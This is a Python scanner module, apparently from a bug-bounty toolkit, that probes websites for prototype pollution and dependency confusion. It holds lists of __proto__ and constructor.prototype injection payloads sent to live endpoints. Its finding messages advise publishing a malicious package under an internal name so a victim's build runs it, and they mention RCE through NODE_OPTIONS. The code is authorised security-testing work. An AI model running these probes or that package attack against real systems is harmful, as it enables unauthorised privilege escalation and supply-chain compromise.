"""
steps/proto_dep.py — Prototype Pollution & Dependency Confusion Scanner

Prototype Pollution:
  1. Client-side: scan JS files for unsafe merge/extend/set patterns
  2. Server-side (Node.js): inject __proto__ / constructor.prototype via JSON POST
  3. Query string pollution: ?__proto__[admin]=1
  4. Path traversal pollution: nested object key pollution
  5. Pollution via URL fragment (#__proto__[x]=1 in SPAs)

Dependency Confusion:
  1. Extract internal package names from package.json / yarn.lock / package-lock.json
  2. Extract from JS bundle comments (/* @license ... */ style)
  3. Check npm/PyPI/RubyGems for squatted public versions of internal names
  4. Detect scoped packages (@company/internal) published on public registries
  5. Check .npmrc / pip.conf / requirements.txt for custom registry indicators
"""

from __future__ import annotations

import asyncio
import json
import re
from typing import Dict, List, Optional
from urllib.parse import urlparse

import aiohttp

from core.bugbounty.web.scanner.steps.deep import register_step
from core.bugbounty.web.scanner.plugin_registry import PLUGIN_REGISTRY

_SAFE_HEADERS = {"Accept-Encoding": "gzip, deflate", "User-Agent": "Mozilla/5.0"}

PLUGIN_REGISTRY.register_ui_tab(
    id="proto_dep",
    name="Proto/Dep",
    icon="⚡",
    color="purple",
    render_js=r'''
const sev = (it.severity || 'info').toLowerCase();
const sevCls = sev === 'critical' || sev === 'high' ? 'sev-critical-b sev-high-b'
             : sev === 'medium' ? 'sev-medium-b' : 'sev-info-b';
const catColors = { proto_pollution:'#a78bfa', dep_confusion:'#ef4444' };
const dot = catColors[it.category] || '#a78bfa';
return `<div class="finding-card" style="border-left:3px solid ${dot};margin-bottom:0.65rem;">
  <div style="display:flex;justify-content:space-between;align-items:flex-start;gap:0.5rem;margin-bottom:0.35rem;">
    <div style="display:flex;align-items:center;gap:0.5rem;">
      <span style="width:8px;height:8px;border-radius:50%;background:${dot};flex-shrink:0;display:inline-block;"></span>
      <span style="font-weight:800;font-size:0.82rem;color:white;">${(it.probe||'').replace(/_/g,' ').toUpperCase()}</span>
    </div>
    <span class="sev-badge ${sevCls}">${sev.toUpperCase()}</span>
  </div>
  <div style="font-family:'Space Mono',monospace;font-size:0.68rem;color:rgba(255,255,255,0.5);margin-bottom:0.35rem;">${it.url || ''}</div>
  <div class="finding-desc" style="font-size:0.72rem;">${it.detail || ''}</div>
  ${it.packages ? `<div style="margin-top:0.4rem;display:flex;flex-wrap:wrap;gap:0.3rem;">${it.packages.slice(0,8).map(p=>`<span style="font-family:'Space Mono',monospace;font-size:0.55rem;background:rgba(239,68,68,0.1);border:1px solid rgba(239,68,68,0.2);border-radius:4px;padding:2px 6px;color:#fca5a5;">${p}</span>`).join('')}</div>` : ''}
  ${it.pattern ? `<div style="margin-top:0.35rem;font-family:'Space Mono',monospace;font-size:0.6rem;color:#c4b5fd;">Pattern: ${it.pattern}</div>` : ''}
</div>`;
''',
)

# ── Prototype pollution patterns in JS source ──────────────────────────────────
PP_SOURCE_PATTERNS = [
    # Unsafe recursive merge
    (r'function\s+\w*merge\w*\s*\([^)]*\)[^{]*\{[^}]*\[key\][^}]*=', "unsafe-merge"),
    (r'Object\.assign\s*\(\s*\{\}\s*,', "object-assign-shallow"),
    # jQuery extend (deep:true)
    (r'\$\.extend\s*\(\s*true\s*,', "jquery-extend-deep"),
    # lodash merge/set (vulnerable versions)
    (r'_\.merge\s*\(', "lodash-merge"),
    (r'_\.set\s*\(', "lodash-set"),
    (r'_\.setWith\s*\(', "lodash-setWith"),
    # Hoek merge (old Hapi.js)
    (r'hoek\.merge\s*\(', "hoek-merge"),
    # Manual property assignment from user-controlled key
    (r'obj\s*\[\s*key\s*\]\s*=\s*(?:value|val|data)', "dynamic-key-assign"),
    # __proto__ in string (could be reflection point)
    (r'["\']__proto__["\']', "proto-string-literal"),
    (r'constructor\.prototype', "constructor-prototype"),
]

# ── Server-side pollution payloads ─────────────────────────────────────────────
SSPP_JSON_PAYLOADS = [
    # Standard __proto__ pollution
    {"__proto__": {"polluted": "true", "isAdmin": True}},
    # Constructor pollution
    {"constructor": {"prototype": {"polluted": "true"}}},
    # Nested key pollution
    {"a": {"__proto__": {"polluted": "true"}}},
]

SSPP_QS_PAYLOADS = [
    "?__proto__[polluted]=true",
    "?__proto__[isAdmin]=true",
    "?constructor[prototype][polluted]=true",
    "?__proto__.polluted=true",
]

# ── Dependency confusion file targets ─────────────────────────────────────────
DEP_FILES = [
    "/package.json",
    "/package-lock.json",
    "/yarn.lock",
    "/.npmrc",
    "/requirements.txt",
    "/Pipfile",
    "/Pipfile.lock",
    "/Gemfile",
    "/go.mod",
    "/composer.json",
    "/build.gradle",
    "/pom.xml",
]

# Internal package name heuristics
INTERNAL_PKG_RX = re.compile(
    r'@(?:internal|private|corp|company|org|inc|enterprise|local)\/'
    r'|(?:internal|private|corp)-(?:utils|lib|sdk|api|core|common|shared)',
    re.I,
)

# Scope patterns that suggest private packages
SCOPED_PKG_RX = re.compile(r'"(@[a-z][a-z0-9\-]*\/[a-z][a-z0-9\-]+)"\s*:', re.I)
UNSCOPED_INTERNAL_RX = re.compile(
    r'"((?:internal|private|corp|company|[a-z]{2,6}-internal|[a-z]{2,6}-private)'
    r'[a-z0-9\-]*)"\s*:\s*"[^"]+"',
    re.I,
)


async def _fetch(session, url, *, timeout=12):
    try:
        async with session.get(
            url, headers=_SAFE_HEADERS,
            timeout=aiohttp.ClientTimeout(total=timeout), ssl=False,
        ) as r:
            body = await r.read()
            return r.status, body
    except Exception:
        return 0, b""


async def _fetch_text(session, url, *, timeout=12):
    status, body = await _fetch(session, url, timeout=timeout)
    return status, body.decode("utf-8", errors="replace")


# ─────────────────────────────────────────────────────────────────────────────
# Prototype pollution probes
# ─────────────────────────────────────────────────────────────────────────────

async def _probe_js_source(session, url: str) -> List[Dict]:
    """Scan JS files for prototype pollution source patterns."""
    findings = []
    if not re.search(r'\.js(?:\?|$)', url, re.I):
        return findings

    status, text = await _fetch_text(session, url, timeout=20)
    if status != 200 or len(text) < 100:
        return findings

    for pattern, label in PP_SOURCE_PATTERNS:
        matches = re.findall(pattern, text[:50000])  # first 50kb only
        if matches:
            findings.append({
                "category": "proto_pollution",
                "probe":    "js_source_pattern",
                "severity": "medium",
                "url":      url,
                "pattern":  label,
                "detail":   (
                    f"Prototype pollution pattern '{label}' in JS source. "
                    f"{len(matches)} occurrence(s). "
                    "Test: inject {\"__proto__\":{\"isAdmin\":true}} in any JSON POST "
                    "that feeds into a merge/extend/set operation."
                ),
            })

    return findings


async def _probe_sspp_json(session, url: str) -> List[Dict]:
    """Server-side prototype pollution via JSON POST bodies."""
    findings = []
    # Only probe endpoints that likely accept JSON
    if not re.search(r'/api|/update|/config|/settings|/merge|/extend', url, re.I):
        return findings

    hdrs = dict(_SAFE_HEADERS)
    hdrs["Content-Type"] = "application/json"

    # Baseline
    try:
        async with session.get(url, headers=_SAFE_HEADERS,
                               timeout=aiohttp.ClientTimeout(total=10), ssl=False) as r:
            ref_status = r.status
            ref_body = await r.read()
    except Exception:
        return findings

    for payload in SSPP_JSON_PAYLOADS:
        try:
            async with session.post(
                url, json=payload, headers=hdrs,
                timeout=aiohttp.ClientTimeout(total=12), ssl=False,
            ) as r:
                p_status = r.status
                p_body   = await r.read()
                p_str    = p_body.decode("utf-8", errors="replace")

                # Look for pollution confirmation
                if "polluted" in p_str or "isAdmin" in p_str:
                    findings.append({
                        "category": "proto_pollution",
                        "probe":    "sspp_json",
                        "severity": "critical",
                        "url":      url,
                        "detail":   (
                            f"Server-side prototype pollution confirmed. "
                            f"Payload {payload} reflected in response. "
                            f"HTTP {p_status}. "
                            "This can lead to RCE in Node.js via __proto__[env][NODE_OPTIONS]."
                        ),
                    })
                    break
                # Status change may indicate pollution altered server behavior
                elif p_status != ref_status and p_status in (200, 500):
                    findings.append({
                        "category": "proto_pollution",
                        "probe":    "sspp_json",
                        "severity": "medium",
                        "url":      url,
                        "detail":   (
                            f"Response status changed after __proto__ injection "
                            f"({ref_status} → {p_status}). "
                            f"Payload: {payload}. "
                            "Investigate further — may indicate server-side pollution."
                        ),
                    })
        except Exception:
            continue

    return findings


async def _probe_sspp_qs(session, url: str) -> List[Dict]:
    """Server-side prototype pollution via query string."""
    findings = []

    # Baseline
    ref_status, ref_body, _ = await _fetch_full(session, url)
    if ref_status == 0:
        return findings

    for qs_payload in SSPP_QS_PAYLOADS:
        probe_url = url + qs_payload
        status, body, _ = await _fetch_full(session, probe_url)
        body_str = body.decode("utf-8", errors="replace")

        if "polluted" in body_str or "isAdmin" in body_str:
            findings.append({
                "category": "proto_pollution",
                "probe":    "sspp_qs",
                "severity": "critical",
                "url":      probe_url,
                "detail":   (
                    f"QS prototype pollution confirmed: {qs_payload} reflected. "
                    "Test for privilege escalation by checking if isAdmin is now trusted."
                ),
            })
            break
        elif status == 500 and ref_status != 500:
            findings.append({
                "category": "proto_pollution",
                "probe":    "sspp_qs",
                "severity": "medium",
                "url":      probe_url,
                "detail":   (
                    f"500 error on __proto__ QS injection ({qs_payload}). "
                    "Server may be processing prototype keys — investigate manually."
                ),
            })

    return findings


async def _fetch_full(session, url, *, headers=None, timeout=12):
    hdrs = dict(_SAFE_HEADERS)
    if headers:
        hdrs.update(headers)
    try:
        async with session.get(url, headers=hdrs,
                               timeout=aiohttp.ClientTimeout(total=timeout), ssl=False) as r:
            body = await r.read()
            return r.status, body, dict(r.headers)
    except Exception:
        return 0, b"", {}


# ─────────────────────────────────────────────────────────────────────────────
# Dependency confusion probes
# ─────────────────────────────────────────────────────────────────────────────

def _extract_packages(content: str, filename: str) -> List[str]:
    """Extract package names from dependency files."""
    packages = []

    if "package.json" in filename or "package-lock.json" in filename:
        try:
            data = json.loads(content)
            for section in ("dependencies", "devDependencies", "peerDependencies"):
                packages.extend(data.get(section, {}).keys())
        except Exception:
            # Fallback: regex
            packages.extend(re.findall(r'"(@?[a-z][a-z0-9\-_@/]+)"\s*:\s*"[^"]+"', content))

    elif "yarn.lock" in filename:
        packages.extend(re.findall(r'^"?(@?[a-z][a-z0-9\-_@/]+)@', content, re.M))

    elif "requirements.txt" in filename or "Pipfile" in filename:
        packages.extend(re.findall(r'^([a-zA-Z][a-zA-Z0-9\-_]+)', content, re.M))

    elif "Gemfile" in filename:
        packages.extend(re.findall(r"gem\s+'([a-z][a-z0-9\-_]+)'", content))

    elif "go.mod" in filename:
        packages.extend(re.findall(r'require\s+([a-z][^\s]+)', content))

    return list(set(packages))


def _identify_internal_packages(packages: List[str]) -> List[str]:
    """Filter packages that look internal/private."""
    internal = []
    for pkg in packages:
        if INTERNAL_PKG_RX.search(pkg):
            internal.append(pkg)
        elif len(pkg) > 3 and re.match(r'^[a-z]{2,6}-[a-z]', pkg):
            # Short prefix style: tt-core, fb-utils, etc.
            # High false positive risk — only flag if no public npm record
            internal.append(pkg)
    return list(set(internal))


async def _check_npm_exists(session, package_name: str) -> bool:
    """Check if a package exists on the public npm registry."""
    url = f"https://registry.npmjs.org/{package_name}"
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=8)) as r:
            return r.status == 200
    except Exception:
        return False


async def _check_pypi_exists(session, package_name: str) -> bool:
    """Check if a package exists on PyPI."""
    url = f"https://pypi.org/pypi/{package_name}/json"
    try:
        async with session.get(url, timeout=aiohttp.ClientTimeout(total=8)) as r:
            return r.status == 200
    except Exception:
        return False


async def _probe_dep_confusion(session, base_url: str) -> List[Dict]:
    findings = []

    for dep_file in DEP_FILES:
        url = base_url.rstrip("/") + dep_file
        status, text = await _fetch_text(session, url, timeout=10)
        if status != 200 or len(text) < 10:
            continue

        packages = _extract_packages(text, dep_file)
        internal = _identify_internal_packages(packages)

        if not internal:
            # Still flag that the file is exposed
            findings.append({
                "category": "dep_confusion",
                "probe":    "dep_file_exposed",
                "severity": "low",
                "url":      url,
                "detail":   (
                    f"Dependency file exposed: {dep_file} ({len(packages)} packages). "
                    "Reveals tech stack, internal tool names, and version constraints."
                ),
            })
            continue

        # Check npm for scoped/internal packages
        not_on_npm = []
        check_tasks = []
        for pkg in internal[:10]:
            if pkg.startswith("@") or "npm" in dep_file or "package" in dep_file:
                check_tasks.append((pkg, _check_npm_exists(session, pkg)))
            elif "requirements" in dep_file or "Pipfile" in dep_file:
                check_tasks.append((pkg, _check_pypi_exists(session, pkg)))

        for pkg, coro in check_tasks:
            try:
                exists = await coro
                if not exists:
                    not_on_npm.append(pkg)
            except Exception:
                pass

        if not_on_npm:
            findings.append({
                "category": "dep_confusion",
                "probe":    "dep_confusion_candidate",
                "severity": "critical",
                "url":      url,
                "packages": not_on_npm,
                "detail":   (
                    f"Dependency confusion candidates: {len(not_on_npm)} internal package(s) "
                    f"not found on public registry. "
                    f"Publish a malicious package with the same name at a higher version. "
                    f"If the build pipeline fetches from public registry first, it will execute your code. "
                    f"File: {dep_file}"
                ),
            })
        elif internal:
            findings.append({
                "category": "dep_confusion",
                "probe":    "internal_pkg_exposed",
                "severity": "medium",
                "url":      url,
                "packages": internal[:10],
                "detail":   (
                    f"{len(internal)} internal package name(s) exposed in {dep_file}. "
                    "Verify these are not publishable to public registries. "
                    "Check .npmrc / pip.conf for private registry config."
                ),
            })

    return findings


@register_step("proto_dep")
async def step_proto_dep(ctx, batch: List[str], tm) -> None:
    http_eps = [u for u in batch if u.startswith("http")]
    js_eps   = [u for u in http_eps if re.search(r'\.m?js(?:\?|$)', u, re.I)]

    # Collect unique base URLs for dependency file probing
    base_urls = list({
        f"{urlparse(u).scheme}://{urlparse(u).netloc}"
        for u in http_eps
    })

    if not http_eps and not base_urls:
        return

    tm.append_log(
        ctx.target_id,
        f"[proto_dep] {len(js_eps)} JS files, {len(base_urls)} base URL(s), "
        f"{len(http_eps)} API endpoints"
    )

    connector = aiohttp.TCPConnector(ssl=False, limit=15)
    async with aiohttp.ClientSession(
        connector=connector,
        timeout=aiohttp.ClientTimeout(total=20),
        headers=_SAFE_HEADERS,
    ) as session:

        all_findings: List[Dict] = []
        sem = asyncio.Semaphore(5)

        # JS source scan
        async def _scan_js(url):
            async with sem:
                results = await _probe_js_source(session, url)
                all_findings.extend(results)

        # API pollution probes
        async def _scan_api(url):
            async with sem:
                r1 = await _probe_sspp_json(session, url)
                r2 = await _probe_sspp_qs(session, url)
                all_findings.extend(r1 + r2)

        # Dependency confusion
        async def _scan_deps(base_url):
            async with sem:
                results = await _probe_dep_confusion(session, base_url)
                all_findings.extend(results)

        await asyncio.gather(
            *(_scan_js(u) for u in js_eps[:50]),
            *(_scan_api(u) for u in http_eps[:20]),
            *(_scan_deps(b) for b in base_urls[:5]),
            return_exceptions=True,
        )

        if all_findings:
            tm.add_plugin_data(ctx.target_id, "proto_dep", all_findings)
            for f in all_findings:
                cat = f.get("category", "proto_dep")
                tm.add_finding(
                    ctx.target_id,
                    f["severity"],
                    f"{cat.replace('_',' ').title()}: {f['probe'].replace('_',' ').title()}",
                    f"{f['url']} — {f['detail'][:200]}",
                )

        tm.append_log(ctx.target_id, f"[proto_dep] Done — {len(all_findings)} finding(s)")